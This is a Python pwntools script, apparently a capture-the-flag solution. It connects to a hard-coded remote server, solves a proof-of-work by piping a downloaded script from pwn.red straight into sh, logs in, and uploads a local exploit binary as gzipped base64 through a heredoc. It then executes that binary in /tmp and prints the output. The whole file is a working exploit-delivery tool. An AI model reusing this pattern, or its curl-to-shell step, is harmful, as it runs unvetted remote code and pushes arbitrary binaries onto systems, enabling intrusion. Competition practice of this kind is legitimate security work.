#!/usr/bin/env python3
from pwn import *
import subprocess
import gzip
import base64

context.log_level = 'info'

HOST = "34.26.243.6"
PORT = 5000

def solve_pow(challenge):
    result = subprocess.run(
        ["sh", "-c", f"curl -sSfL https://pwn.red/pow | sh -s {challenge}"],
        capture_output=True, text=True, timeout=120
    )
    return result.stdout.strip()

# Read and compress exploit
with open("mini", "rb") as f:
    exploit_data = f.read()

compressed = gzip.compress(exploit_data, compresslevel=9)
encoded = base64.b64encode(compressed).decode()
log.info(f"Exploit: {len(exploit_data)} bytes, encoded: {len(encoded)}")

# Connect
io = remote(HOST, PORT)

# Handle PoW
io.recvuntil(b"sh -s ")
challenge = io.recvuntil(b"\n").decode().strip()
log.info(f"PoW: {challenge}")
io.recvuntil(b"solution: ")

solution = solve_pow(challenge)
io.sendline(solution.encode())

# Wait for login
io.recvuntil(b"login: ", timeout=120)
io.sendline(b"ctf")
io.recvuntil(b"$ ")
log.info("Logged in")

io.sendline(b"cd /tmp")
io.recvuntil(b"$ ")

# Heredoc transfer
log.info("Transferring...")
io.sendline(b"cat > /tmp/e.b64 << 'EOF'")

chunk_size = 76
for i in range(0, len(encoded), chunk_size):
    io.send(encoded[i:i+chunk_size].encode() + b"\n")

io.sendline(b"EOF")
io.recvuntil(b"$ ", timeout=300)
log.info("Transfer done")

io.sendline(b"base64 -d /tmp/e.b64 | gunzip > /tmp/e && chmod +x /tmp/e")
io.recvuntil(b"$ ", timeout=30)

io.sendline(b"ls -la /tmp/e")
io.recvuntil(b"$ ")

log.info("Running...")
io.sendline(b"/tmp/e 2>&1; echo DONE")

# Collect all output
output = b""
while True:
    try:
        chunk = io.recv(4096, timeout=30)
        output += chunk
        if b"DONE" in output:
            break
    except:
        break

print("\n" + "="*60)
print("OUTPUT:")
print("="*60)
print(output.decode(errors='ignore'))

io.close()
